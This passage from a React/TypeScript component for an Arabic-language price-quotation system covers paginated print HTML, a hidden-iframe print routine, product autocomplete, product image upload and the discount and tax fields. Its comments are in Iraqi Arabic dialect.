.sign-col { flex: 1; border: 1px solid #c7cbe6; border-radius: 10px; padding: 10px 12px; font-family: 'Amiri', serif; color: #47528f; }
.sign-head { font-weight: 700; font-size: 14px; margin-bottom: 8px; text-align: center; }
.sign-row { display: flex; gap: 6px; align-items: flex-end; font-size: 13px; margin-bottom: 12px; }
.sign-row i { flex: 1; border-bottom: 1px dotted #47528f; height: 16px; }
@media print {
  body { background: #fff; margin: 0; padding: 0; }
  .page { width: 210mm; height: 297mm; overflow: visible; page-break-after: always; page-break-inside: avoid; }
  .page:last-child { page-break-after: auto; }
  * { -webkit-print-color-adjust: exact !important; print-color-adjust: exact !important; }
}
</style></head><body>`

    // ── قوالب محتوى الصفحات ──
    // نعرّفها مرة وحدة ونستعملها للقياس وللمخرج النهائي سوه — لو
    // اختلفوا، القياس يصير على صفحة مو الي تنطبع.
    const page1Inner = (rowsHtml: string, withGrand: boolean) => `
    ${headerHtml}
    <div class="info-row-p1">
      <div class="info-item"><div class="label">اسم المشروع والموقع:</div><div class="value">${esc(projectName || '---')}</div></div>
      <div class="info-item"><div class="label">اسم الزبون:</div><div class="value">${esc(customerName)}</div></div>
      <div class="info-item"><div class="label">رقم الهاتف:</div><div class="value">${esc(customerPhone || '---')}</div></div>
      <div class="info-item"><div class="label">العنوان/المحافظة:</div><div class="value">${esc(customerAddress || '---')}</div></div>
    </div>
    <div class="title-right">عرض السعر الاولي</div>
    <hr class="hr">
    <div class="title-right">تفاصيل المنتجات والخدمات</div>
    <table class="data-table">${tableHead}<tbody>${rowsHtml}${withGrand ? grandRowHtml : ''}</tbody></table>`

    const contInner = (rowsHtml: string, pageNo: number, withGrand: boolean) => `
    ${headerHtml}
    <div class="info-row-p2">
      <div class="info-item"><div class="label">اسم الزبون</div><div class="value">${esc(customerName)}</div></div>
      <div class="info-item"><div class="label">التاريخ:</div><div class="value">${qdate}</div></div>
      <div class="info-item"><div class="label">تكملة المنتجات</div><div class="value">صفحة ${pageNo}</div></div>
    </div>
    <hr class="hr">
    <table class="data-table">${tableHead}<tbody>${rowsHtml}${withGrand ? grandRowHtml : ''}</tbody></table>`

    // ── التقسيم بالقياس ──
    const allRows = validItems.map((item, i) => makeItemRow(item, i))

    // صف المجموع الكلي لازم يبقى بنفس صفحة آخر بند — لو انزاح لصفحة
    // لحاله يطلع رقم يتيم بلا جدول. فنحجزله مساحة عند القياس.
    const pages: string[][] = []
    let rest = allRows
    let isFirst = true
    while (rest.length > 0) {
      const build = isFirst
        ? (rows: string) => pageShell(page1Inner(rows, false))
        : (rows: string) => pageShell(contInner(rows, pages.length + 1, false))

      // شكد بند يدخل بلا صف المجموع
      let n = fitRows(build, rest)

      if (n >= rest.length) {
        // كل الباقي يدخل — يعني هاي آخر صفحة، فلازم صف المجموع يلگه
        // محل وياهم.
        const withGrand = fitRows(build, rest, grandRowHtml)
        if (withGrand < rest.length) {
          // ما يلگه. ⚠️ الغلط الي كان هنا: نخلي كل البنود بهاي الصفحة
          // ونطبع المجموع وياهم — فينقص من تحت ويلزك بالبانر. الصح:
          // ننزّل آخر بند للصفحة الجاية حتى المجموع يلگه محل هناك.
          n = Math.max(1, rest.length - 1)
        }
      }

      pages.push(rest.slice(0, n))
      rest = rest.slice(n)
      isFirst = false
    }
    if (pages.length === 0) pages.push([])

    const lastPageIdx = pages.length - 1
    const productPagesHtml = pages.map((rows, pi) => {
      const withGrand = pi === lastPageIdx
      const inner = pi === 0
        ? page1Inner(rows.join(''), withGrand)
        : contInner(rows.join(''), pi + 1, withGrand)
      return pageShell(inner)
    }).join('\n')

    const termsHtml = terms.filter((t) => t.trim()).map((t, i) => `<li><span class="num">${i + 1}.</span>${esc(t)}</li>`).join('')

    const notesText = notes.trim() || 'لا توجد ملاحظات'


    const printHtml = `${docHead}


<!-- صفحات المنتجات: عددها ومحتواها يُحدَّدان بالقياس، لا برقم ثابت -->
${productPagesHtml}

<!-- SUMMARY PAGE -->
${pageShell(`
    ${headerHtml}
    <div class="info-row-p2">
      <div class="info-item"><div class="label">اسم الزبون</div><div class="value">${esc(customerName)}</div></div>
      <div class="info-item"><div class="label">رقم العرض:</div><div class="value">${esc(quotationNumber || '---')}</div></div>
      <div class="info-item"><div class="label">التاريخ:</div><div class="value">${qdate}</div></div>
    </div>
    <hr class="hr">
    <div class="title-right">ملخص المبالغ</div>
    <div class="summary-list">
      <div class="summary-item tt"><span class="sum-label">اجمالي قيمة العرض</span><span class="sum-value">د.ع ${fmt(grandTotal)}</span></div>
      <div class="summary-item tt"><span class="sum-label">نسبة الخصم</span><span class="sum-value">${Math.round(discountPercent * 100) / 100}%</span></div>
      <div class="summary-item tt"><span class="sum-label">قيمة الخصم</span><span class="sum-value">د.ع ${fmt(discountValue)}</span></div>
      ${taxPercent ? `<div class="summary-item tt"><span class="sum-label">الضريبة ${Math.round(taxPercent * 100) / 100}%</span><span class="sum-value">د.ع ${fmt(taxValue)}</span></div>` : ''}
      <div class="summary-item highlight"><span class="sum-label">${taxPercent ? 'الصافي بعد الخصم والضريبة' : 'الصافي بعد الخصم'}</span><span class="sum-value">د.ع ${fmt(netTotal)}</span></div>
    </div>
    <hr class="hr-light">
    <div class="notes-title">ملاحظات خاصة بالعرض:</div>
    <hr class="hr-light" style="margin: 6px 0 8px 0;">
    <div class="notes-content">${esc(notesText)}</div>
    <hr class="hr-light">
    <div class="title-center">شروط واحكام عرض السعر</div>
    <ol class="terms-list">${termsHtml}</ol>
    ${withSignature ? `<div class="sign-box">
      <div class="sign-col"><div class="sign-head">توقيع الزبون</div><div class="sign-row">الاسم: <span>${esc(customerName)}</span></div><div class="sign-row">التوقيع: <i></i></div><div class="sign-row">التاريخ: <i></i></div></div>
      <div class="sign-col"><div class="sign-head">عن ${COMPANY_LEGAL_AR}</div><div class="sign-row">الاسم: <i></i></div><div class="sign-row">التوقيع والختم: <i></i></div><div class="sign-row">التاريخ: <i></i></div></div>
    </div>` : ''}
    <div class="thank-section">
      <div class="thank-title">كلمة شكر وتقدير</div>
      <div class="thank-text">تتقدم ${COMPANY_LEGAL_AR} بخالص الشكر والتقدير على ثقتكم الكريمة، ونتطلع إلى أن نكون عند حسن ظنكم في تقديم أفضل الحلول التقنية والخدمات الهندسية المتخصصة. نؤكد لكم أننا نضع رضاكم في مقدمة أولوياتنا.</div>
      <div class="signature">مع خالص التحية والاحترام - إدارة شركة الأماني</div>
    </div>
`)}

</body></html>`

    return printHtml
  }

  // صور الطباعة صارت ملفات حقيقية مو نص مضمّن بالكود. نافذة الطباعة
  // تنفتح فاضية (about:blank)، والمسار النسبي ما ينحل جواها — فنخليه
  // مطلق بأصل الموقع حتى الصورة توصلها.
  const _IMG_VSTRIP = new URL(vstripUrl, window.location.origin).href
  const _IMG_FBANNER = new URL(bannerUrl, window.location.origin).href

  const handlePrint = async (withImages = true, snap: Quotation | null = null) => {
    const html = await htmlOrAskZero(withImages, snap)
    if (!html) return
    // (ع) 10-14: بنفس النافذة — إطار مخفي بدل تاب about:blank جديد
    const frame = document.createElement('iframe')
    frame.style.cssText = 'position:fixed;right:0;bottom:0;width:0;height:0;border:0;visibility:hidden'
    document.body.appendChild(frame)
    const printWindow = frame.contentWindow
    if (!printWindow) { frame.remove(); return }
    printWindow.document.open()
    printWindow.document.write(html)
    printWindow.document.close()
    printWindow.onafterprint = () => setTimeout(() => frame.remove(), 500)
    // الصور صارت تنجلب من السيرفر بدل ما تكون مضمّنة بالنص، فننتظرها
    // تخلص قبل الطباعة — وإلا الطباعة تطلع بلا بانر لو انفتحت قبلها.
    // (المهلة الثابتة القديمة جانت تكفي لأن الصور جانت جاهزة بالنص.)
    const images = Array.from(printWindow.document.images)
    const ready = images.map((img) =>
      img.complete
        ? Promise.resolve()
        : new Promise<void>((resolve) => {
            img.onload = () => resolve()
            img.onerror = () => resolve() // صورة ما وصلت ما توقف الطباعة
          }),
    )
    // مهلة قصوى ٥ ثواني حتى ما تنحبس الطباعة لو صورة علقت
    void Promise.race([
      Promise.all(ready),
      new Promise((resolve) => setTimeout(resolve, 5000)),
    ]).then(() => setTimeout(() => { printWindow.focus(); printWindow.print() }, 150))
  }

  // المعاينة: نعرض النسخة المطبوعة داخل النظام (مثل ملف PDF) — للاطلاع فقط،
  // ومنها يقرر يعدّل أو يسوي عرض جديد أو يرجع لإدارة المشاريع.
  // لما ننطلب المعاينة تلقائياً (?preview=1) نستنى تنتهي التعبئة ثم نبنيها
  useEffect(() => {
    if (!wantsPreview || loadingQuotation) return
    // نأجّلها لمهمة صغيرة حتى ما نغيّر الحالة داخل جسم الـeffect مباشرةً
    queueMicrotask(() => {
      const html = buildPrintHtml(true, null, true)
      if (html) setPreviewHtml(html)
      setWantsPreview(false)
    })
    // buildPrintHtml تقرأ الحالة الحالية فقط، ما نحتاج نراقبها كلها
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [wantsPreview, loadingQuotation])

  const openPreview = async () => {
    const html = await htmlOrAskZero(true, null)
    if (html) setPreviewHtml(html)
  }
  const pickVersion = (snap: Quotation | null, version: number | null) => {
    setViewSnap(snap && version != null ? { snap, version } : null)
    const html = buildPrintHtml(true, snap, true)
    if (html) setPreviewHtml(html)
  }

  // البحث عن المنتج وانت تكتب العرض — لازم يمر بالتطبيع العربي مثل
  // باقي النظام: بدونه «كامره» ما تلكه «كاميرة» والموظف يظن المنتج
  // مو بالكتالوك فيكتبه يدوي — فينخلق منتج مكرر بسعر مختلف.
  const filteredProducts = products.filter(p =>
    activeAutocomplete !== null
      ? matches([p.name], items[activeAutocomplete]?.productName || '')
      : false,
  )

  // (دازاي 10-29) صورة المنتج: اختيار ملف، أو سحب وإفلات، أو لصق سكرين شوت (Ctrl+V).
  const [pmDrag, setPmDrag] = useState(false)
  const takeImageFile = (file?: File | null) => {
    if (!file || !file.type.startsWith('image/')) return false
    // (٧ل، 11-05) الصورة ترفع لمخزن الملفات مثل شاشة المنتجات — چانت تنحفظ base64
    // داخل القاعدة، فكل فتحة لقائمة المنتجات تنزّل صور الكل ويا البيانات.
    // المعاينة فورية من الجهاز، وبعدين تتبدّل برابط الملف.
    const reader = new FileReader()
    reader.onload = () => setPmImage((cur) => cur || (reader.result as string))
    reader.readAsDataURL(file)
    setPmImage('')
    api.uploadFile(file, 'products')
      .then((res) => setPmImage(res.url))
      .catch(() => { /* فشل الرفع: تبقى المعاينة base64 وتنحفظ مثل قبل — ما نضيّع الصورة */ })
    return true
  }
  const handleImageUpload = (e: React.ChangeEvent<HTMLInputElement>) => {
    takeImageFile(e.target.files?.[0])
    e.target.value = ''
  }
  // اللصق يشتغل بأي مكان بنافذة المنتجات — حتى لو المؤشر بحقل الاسم. نص عادي ما نلمسه.
  useEffect(() => {
    if (!showProductModal) return
    const onPaste = (e: ClipboardEvent) => {
      const item = Array.from(e.clipboardData?.items ?? []).find((i) => i.kind === 'file' && i.type.startsWith('image/'))
      if (item && takeImageFile(item.getAsFile())) e.preventDefault()
    }
    document.addEventListener('paste', onPaste)
    return () => document.removeEventListener('paste', onPaste)
  }, [showProductModal])

  const handlePmSave = async () => {
    if (!pmName.trim()) { setPmStatus('⚠ أدخل اسم المنتج'); return }
    if (pmSaving) return
    setPmSaving(true)
    setPmStatus('⏳ جاري الحفظ...')
    try {
      await api.createProduct({ name: pmName, unit: pmUnit, defaultPrice: pmPrice, imageBase64: pmImage || undefined })
      setPmName(''); setPmUnit('قطعة'); setPmPrice(0); setPmImage('')
      setPmStatus('✓ تم الحفظ بنجاح')
      const prods = await api.getProducts()
      setProducts(prods ?? [])
    } catch {
      setPmStatus('✕ فشل الحفظ')
    } finally { setPmSaving(false) }
  }

  const handlePmDelete = async (id: string) => {
    if (!(await askConfirm('حذف المنتج؟'))) return
    try {
      await api.deleteProduct(id)
      const prods = await api.getProducts()
      setProducts(prods)
    } catch (e) {
      console.error(e)
    }
  }

  return (
    <div style={{ direction: 'rtl', fontFamily: "'Cairo', 'Tajawal', sans-serif", maxWidth: '1000px', margin: '0 auto' }}>
      <BackLink to="/quotations" className="mb-2" />

      {/* ===== App Header ===== */}
      <div style={{
        background: 'linear-gradient(135deg, #1a237e, #283593)',
        color: 'white',
        textAlign: 'center',
        padding: '28px 20px 22px',
        borderRadius: '0 0 16px 16px',
        marginBottom: '24px',
      }}>
        <div style={{ fontSize: '32px', fontWeight: 800, marginBottom: '6px' }}>شركة الأماني</div>
        <div style={{ fontSize: '13px', color: '#ffecb3', marginBottom: '4px' }}>للتجارة العامة والاستثمارات العقارية والوكالات التجارية محدودة المسؤولية</div>
        <div style={{ fontSize: '16px', fontWeight: 700, marginTop: '10px', color: '#ffd54f' }}>
          {isEdit ? `تعديل عرض السعر ${quotationNumber ? '— ' + quotationNumber : ''}` : 'نظام إصدار عروض الأسعار الرسمية'}
        </div>
      </div>

      {loadingQuotation && (
        <div style={{ textAlign: 'center', color: 'var(--t-faint)', padding: '30px' }}>جاري تحميل بيانات العرض...</div>
      )}

      {!loadingQuotation && (
      <>
      {/* ===== Quote Info Section ===== */}
      <div style={{ background: 'var(--sf-card)', borderRadius: '12px', padding: '24px', marginBottom: '20px', boxShadow: '0 2px 12px rgba(0,0,0,0.06)' }}>
        <div style={{ fontSize: '15px', fontWeight: 700, color: 'var(--t-title-alt)', marginBottom: '16px', paddingBottom: '10px', borderBottom: '2px solid var(--bd-line)' }}>
          معلومات العرض الأساسية
        </div>
        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr 1fr', gap: '16px' }}>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>
              <span className="text-t-danger">*</span> رقم العرض
            </label>
            <input readOnly value={quotationNumber} style={inputStyle({ bg: '#eceff1', fw: 700, color: 'var(--t-title-alt)' })} placeholder="تلقائي" />
          </div>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>التاريخ</label>
            <input readOnly value={today} style={inputStyle({ bg: '#eceff1' })} />
          </div>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>
              <span className="text-t-danger">*</span> مدة التنفيذ
            </label>
            <input value={duration} onChange={(e) => setDuration(e.target.value)} placeholder="مثال: 10 أيام عمل" style={inputStyle({})} />
          </div>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>
              ⏳ العرض صالح لغاية
            </label>
            <input type="date" value={validUntil} onChange={(e) => setValidUntil(e.target.value)} style={inputStyle({})} />
            {!validUntil && <span style={{ fontSize: '11px', color: 'var(--t-muted)' }}>الفراغ = ١٥ يوماً من اليوم. وقبل الانتهاء بيومين يصلك تنبيه.</span>}
          </div>
        </div>
      </div>

      {/* ===== Customer Card ===== */}
      <div style={{
        background: 'var(--sf-card)', borderRadius: '12px', marginBottom: '20px',
        border: '2px solid #1a237e', overflow: 'hidden', boxShadow: '0 2px 12px rgba(0,0,0,0.06)',
      }}>
        <div style={{
          background: 'linear-gradient(135deg, #1a237e, #283593)',
          color: 'white', padding: '14px 20px', display: 'flex', alignItems: 'center', gap: '10px',
        }}>
          <span style={{ fontSize: '20px' }}>🏢</span>
          <span style={{ fontSize: '15px', fontWeight: 700 }}>بيانات الزبون</span>
        </div>
        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr 1fr', gap: '0' }}>
          <div style={customerFieldStyle(true)}>
            <label style={customerLabelStyle}><span className="text-t-danger">*</span> اسم الزبون</label>
            <input value={customerName} onChange={(e) => setCustomerName(e.target.value)} placeholder="الاسم الكامل..." style={customerInputStyle} />
          </div>
          <div style={customerFieldStyle(true)}>
            <label style={customerLabelStyle}>رقم الهاتف</label>
            <input value={customerPhone} onChange={(e) => setCustomerPhone(e.target.value)} placeholder="0770-XXX-XXXX" style={customerInputStyle} />
          </div>
          <div style={customerFieldStyle(false)}>
            <label style={customerLabelStyle}>العنوان / المحافظة</label>
            <input value={customerAddress} onChange={(e) => setCustomerAddress(e.target.value)} placeholder="مثال: كربلاء" style={customerInputStyle} />
          </div>
          <div style={{ ...customerFieldStyle(false), gridColumn: '1 / -1', borderTop: '1px solid var(--bd-line)' }}>
            <label style={customerLabelStyle}>اسم المشروع والموقع</label>
            <input value={projectName} onChange={(e) => setProjectName(e.target.value)} placeholder="مثال: منظومة طاقة شمسية..." style={customerInputStyle} />
          </div>
        </div>
      </div>

      {/* ===== Products Table ===== */}
      <div style={{ background: 'var(--sf-card)', borderRadius: '12px', padding: '24px', marginBottom: '20px', boxShadow: '0 2px 12px rgba(0,0,0,0.06)' }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '16px', paddingBottom: '10px', borderBottom: '2px solid var(--bd-line)' }}>
          <span style={{ fontSize: '15px', fontWeight: 700, color: 'var(--t-title-alt)' }}>تفاصيل المنتجات والخدمات</span>
          <button onClick={addRow} style={{
            background: '#1a237e', color: 'white', border: 'none', padding: '9px 18px',
            borderRadius: '8px', cursor: 'pointer', fontWeight: 700, fontSize: '13px', fontFamily: 'inherit',
          }}>+ إضافة بند جديد</button>
        </div>
        <div style={{ overflowX: 'auto' }}>
          <table style={{ width: '100%', borderCollapse: 'collapse', fontSize: '14px' }}>
            <thead>
              <tr>
                <th style={thStyle({ width: '8%' })}>م / الترتيب</th>
                <th style={thStyle({ width: '28%' })}>البيان / المنتج / الخدمة</th>
                <th style={thStyle({ width: '13%' })}>الوحدة</th>
                <th style={thStyle({ width: '13%' })}>العدد</th>
                <th style={thStyle({ width: '15%' })}>السعر (د.ع)</th>
                <th style={thStyle({ width: '17%' })}>الإجمالي (د.ع)</th>
                <th style={thStyle({ width: '5%' })}></th>
              </tr>
            </thead>
            <tbody>
              {items.map((item, index) => (
                <tr
                  key={index}
                  // ⚠️ الإفلات لازم يمنع السلوك الافتراضي بـonDragOver،
                  // وإلا المتصفح ما يعتبر الصف هدفاً أصلاً.
                  onDragOver={(e) => { e.preventDefault(); if (dragIndexRef.current !== null) setOverIndex(index) }}
                  onDrop={(e) => {
                    e.preventDefault()
                    const from = dragIndexRef.current
                    if (from !== null) moveItem(from, index)
                    endDrag()
                  }}
                  style={{
                    borderBottom: '1px solid var(--bd-line)',
                    background: overIndex === index && dragIndex !== null && dragIndex !== index
                      ? 'rgba(44,90,173,0.08)' : undefined,
                    opacity: dragIndex === index ? 0.45 : 1,
                  }}
                >
                  <td style={{ padding: '10px 6px', textAlign: 'center', fontWeight: 700, color: 'var(--t-title-alt)' }}>
                    <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 4 }}>
                      {/* المقبض هو الي ينسحب مو الصف كله: لو الصف كله
                          قابل للسحب، أي تحديد نص بخانة يبدي سحباً. */}
                      <span
                        draggable
                        onDragStart={(e) => {
                          startDrag(index)
                          // ⚠️ setData لازم: فَيَرفُكس (وبعض المتصفحات)
                          // ما يبدي سحباً أصلاً بلا بيانات بالحدث،
                          // فالمقبض يطلع كأنه معطّل عند بعض الموظفين.
                          e.dataTransfer.effectAllowed = 'move'
                          try { e.dataTransfer.setData('text/plain', String(index)) } catch { /* بعض البيئات تمنعها */ }
                        }}
                        onDragEnd={endDrag}
                        title="اسحبني لترتيب البند"
                        style={{ cursor: 'grab', fontSize: 15, lineHeight: 1, color: 'var(--t-muted)', userSelect: 'none' }}
                      >⋮⋮</span>
                      <span>{index + 1}</span>
                      <span style={{ display: 'flex', flexDirection: 'column', gap: 1 }}>
                        <button type="button" aria-label="حرّكه فوق"
                          disabled={index === 0}
                          onClick={() => moveItem(index, index - 1)}
                          style={arrowBtnStyle(index === 0)}>▲</button>
                        <button type="button" aria-label="حرّكه تحت"
                          disabled={index === items.length - 1}
                          onClick={() => moveItem(index, index + 1)}
                          style={arrowBtnStyle(index === items.length - 1)}>▼</button>
                      </span>
                    </div>
                  </td>
                  <td style={{ padding: '10px 6px', position: 'relative' }}>
                    <div ref={(el) => { autocompleteRefs.current[index] = el }} style={{ position: 'relative' }}>
                      <input
                        value={item.productName}
                        onChange={(e) => {
                          updateItem(index, { productName: e.target.value })
                          setActiveAutocomplete(index)
                        }}
                        onFocus={() => setActiveAutocomplete(index)}
                        placeholder="ابحث عن منتج..."
                        autoComplete="off"
                        style={{ ...tableInputStyle, textAlign: 'right' }}
                      />
                      {activeAutocomplete === index && filteredProducts.length > 0 && dropdownRect && (
                        <div style={{
                          position: 'fixed', top: dropdownRect.top, left: dropdownRect.left, width: dropdownRect.width,
                          background: 'var(--sf-card)', borderRadius: '10px', maxHeight: '260px', overflowY: 'auto',
                          zIndex: 1000, boxShadow: '0 8px 30px rgba(0,0,0,0.15)', border: '1px solid var(--bd-line)',
                        }}>
                          {filteredProducts.map((p) => (
                            <div key={p.id} onClick={() => handleProductSelect(index, p)}
                              style={{ padding: '10px 14px', cursor: 'pointer', fontSize: '13px', borderBottom: '1px solid #f5f5f5', display: 'flex', alignItems: 'center', gap: '10px' }}
                              onMouseEnter={(e) => { e.currentTarget.style.background = '#f5f7ff' }}
                              onMouseLeave={(e) => { e.currentTarget.style.background = 'white' }}
                            >
                              {p.imageBase64 ? (
                                <img src={fileUrl(p.imageBase64)} style={{ width: 40, height: 40, objectFit: 'contain', borderRadius: 6, border: '1px solid var(--bd-line)', background: 'var(--sf-sunken)' }} />
                              ) : (
                                <div style={{ width: 40, height: 40, background: 'var(--sf-sunken)', borderRadius: 6, display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: 20 }}>📦</div>
                              )}
                              <div style={{ flex: 1 }}>
                                <div style={{ fontWeight: 700, color: 'var(--t-title-alt)', fontSize: '13px' }}>{p.name}</div>
                                <div style={{ fontSize: '11px', color: 'var(--t-muted)' }}>{fmt(p.defaultPrice ?? 0)} د.ع  {p.unit || 'قطعة'}</div>
                              </div>
                            </div>
                          ))}
                        </div>
                      )}
                    </div>
                  </td>
                  <td style={{ padding: '10px 6px' }}>
                    <input value={item.unit} onChange={(e) => updateItem(index, { unit: e.target.value })} style={{ ...tableInputStyle, width: '80px' }} />
                  </td>
                  <td style={{ padding: '10px 6px' }}>
                    {/* ⚠️ الصفر مسموح بقرار (ع): بند يذكر اسم المادة بس
                        بلا سعر ولا كمية بعد — الزبون يشوف أول شي شنو
                        هو محتاج قبل ما يتحدد التسعير. Number('') = صفر
                        أصلاً، فالخانة الفاضية تتصرف نفس تصرف "٠" الصريح. */}
                    <input type="number" min={0} value={item.quantity}
                      onChange={(e) => {
                        const n = Number(e.target.value)
                        updateItem(index, { quantity: Number.isFinite(n) && n >= 0 ? n : 0 })
                      }}
                      style={{ ...tableInputStyle, width: '80px' }} />
                  </td>
                  <td style={{ padding: '10px 6px' }}>
                    {/* ⚠️ step="any" لازم: بلاه المتصفح يفرض خطوة ١
                        ويرفض الكسور — و«١٥٠٠٠.٥» ما تنكتب أصلاً.
                        والصفر مسموح: بند مجاني أو محسوب بالبوينتات. */}
                    {/* ⚠️ التوسيع عند **الخروج** من الخانة مو عند كل
                        حرف: لو توسّع وهو يكتب، «١.» تصير رقماً وتقفز
                        الخانة تحت إيده. */}
                    <input type="number" min={0} step="any" value={item.unitPrice}
                      onChange={(e) => {
                        const n = Number(e.target.value)
                        updateItem(index, { unitPrice: Number.isFinite(n) && n >= 0 ? n : 0 })
                      }}
                      onBlur={(e) => {
                        const m = readMoney(e.target.value)
                        if (m.converted) {
                          updateItem(index, { unitPrice: m.value })
                          setExpanded((prev) => ({ ...prev, [index]: `${m.typed} ← ${fmtMoney(m.value)}` }))
                        } else {
                          setExpanded((prev) => {
                            if (!(index in prev)) return prev
                            const next = { ...prev }; delete next[index]; return next
                          })
                        }
                      }}
                      style={{ ...tableInputStyle, width: '110px' }} />
                    {/* «كتبت ١.٥ وحفظناها ١٬٥٠٠» — التبديل بالفلوس
                        ما يصير بالخفية ولو كان صحيحاً. */}
                    {expanded[index] && (
                      <div style={{ fontSize: '10px', fontWeight: 700, color: 'var(--t-info)', marginTop: 2 }}>
                        {expanded[index]} د.ع
                      </div>
                    )}
                  </td>
                  <td style={{ padding: '10px 6px', textAlign: 'center', fontWeight: 700, color: 'var(--t-title-alt)' }}>{fmt(item.totalPrice)}</td>
                  <td style={{ padding: '10px 6px', textAlign: 'center' }}>
                    <button type="button" onClick={() => removeRow(index)} style={{
                      background: '#c62828', color: 'white', border: 'none', padding: '6px 10px',
                      borderRadius: '6px', cursor: 'pointer', fontSize: '12px', fontFamily: 'inherit',
                    }}>حذف</button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      {/* ===== Discount Card ===== */}
      <div style={{
        background: 'linear-gradient(135deg, #fff8e1, #ffecb3)',
        border: '2px solid #ffa000', borderRadius: '12px', padding: '24px', marginBottom: '20px',
      }}>
        <div style={{ fontSize: '15px', fontWeight: 700, color: 'var(--t-warning)', marginBottom: '16px', paddingBottom: '10px', borderBottom: '2px solid #ffe082' }}>
          الخصم والضريبة والصافي
        </div>
        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(150px, 1fr))', gap: '16px', maxWidth: '860px', margin: '0 auto' }}>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>نسبة الخصم (%)</label>
            {/* ⚠️ step="any" لازم: بلاه المتصفح يفرض خطوة ١ ويرفض الكسور
                (نفس درس سعر الوحدة) — و«١.٥٪» ما تنكتب أصلاً بلوحة
                مفاتيح الموبايل. */}
            <input type="number" min={0} max={100} step="any" value={Math.round(discountPercent * 100) / 100}
              onChange={(e) => {
                const n = Number(e.target.value)
                setDiscountPercent(Number.isFinite(n) ? n : 0)
              }}
              style={inputStyle({})} />
          </div>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>قيمة الخصم (د.ع) — اكتب مبلغ أو نسبة</label>
            {/* بلاغ #60 (11-27): الخصم ينكتب مبلغ هم — تنحسب النسبة منه، والخادم يخزنها نفسها */}
            <input type="number" min={0} step="any"
              value={discountAmountText ?? (discountValue ? Math.round(discountValue) : 0)}
              onChange={(e) => {
                setDiscountAmountText(e.target.value)
                const v = Math.max(0, Number(e.target.value) || 0)
                setDiscountPercent(grandTotal > 0 ? Math.min(100, (v / grandTotal) * 100) : 0)
              }}
              onBlur={() => setDiscountAmountText(null)}
              style={inputStyle({ bg: '#fff', fw: 700, color: 'var(--t-danger)', ta: 'center' })} />
          </div>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>نسبة الضريبة (%) — تُضاف بعد الخصم</label>
            <input type="number" min={0} max={100} step="any" value={Math.round(taxPercent * 100) / 100}
              onChange={(e) => {
                const n = Number(e.target.value)
                setTaxPercent(Number.isFinite(n) ? Math.min(100, Math.max(0, n)) : 0)
              }}
              style={inputStyle({})} />
            {taxPercent > 0 && <div style={{ fontSize: '12px', marginTop: '4px', color: 'var(--t-body)' }}>قيمة الضريبة: {fmt(taxValue)} د.ع</div>}
          </div>
          <div>
            <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>{taxPercent ? 'الصافي بعد الخصم والضريبة (د.ع)' : 'الصافي بعد الخصم (د.ع)'}</label>
            <input readOnly value={fmt(netTotal) + ' د.ع'} style={inputStyle({ bg: '#fff', fw: 700, color: 'var(--t-success)', ta: 'center' })} />
          </div>
        </div>
      </div>

      {/* ===== Notes ===== */}
      <div style={{ background: 'var(--sf-card)', borderRadius: '12px', padding: '24px', marginBottom: '20px', boxShadow: '0 2px 12px rgba(0,0,0,0.06)' }}>
        <div style={{ fontSize: '15px', fontWeight: 700, color: 'var(--t-title-alt)', marginBottom: '16px', paddingBottom: '10px', borderBottom: '2px solid var(--bd-line)' }}>
          ملاحظات خاصة بالعرض
        </div>
        <textarea value={notes} onChange={(e) => setNotes(e.target.value)} placeholder="اكتب هنا أي ملاحظات إضافية..."
          rows={4} style={{ width: '100%', padding: '12px 14px', border: '1.5px solid var(--bd-line)', borderRadius: '8px', fontSize: '14px', fontFamily: 'inherit', boxSizing: 'border-box' as const, outline: 'none', resize: 'vertical' }} />
      </div>

      {/* ===== شروط وأحكام هذا العرض — (ع) 10-14 ===== */}
      <div style={{ background: 'var(--sf-card)', borderRadius: '12px', padding: '24px', marginBottom: '20px', boxShadow: '0 2px 12px rgba(0,0,0,0.06)' }}>
        <div style={{ display: 'flex', flexWrap: 'wrap', gap: '8px', alignItems: 'center', justifyContent: 'space-between', fontSize: '15px', fontWeight: 700, color: 'var(--t-title-alt)', marginBottom: '16px', paddingBottom: '10px', borderBottom: '2px solid var(--bd-line)' }}>
          <span>📜 شروط وأحكام هذا العرض {ownTerms ? '' : <small style={{ color: '#64748b', fontWeight: 400 }}>(الافتراضية)</small>}</span>
          <label style={{ display: 'flex', alignItems: 'center', gap: '6px', fontSize: '13px', fontWeight: 600, cursor: 'pointer' }}>
            <input type="checkbox" checked={customerSignature} onChange={(e) => setCustomerSignature(e.target.checked)} />
            ✍️ إضافة توقيع الزبون (للعروض التي تُضاف إلى العقود)
          </label>
          <span style={{ display: 'flex', gap: '6px' }}>
            <button type="button" onClick={() => setOwnTerms([...terms, ''])} style={{ background: '#1565c0', color: 'white', border: 'none', padding: '6px 12px', borderRadius: '8px', cursor: 'pointer', fontFamily: 'inherit', fontSize: '12px', fontWeight: 700 }}>+ شرط</button>
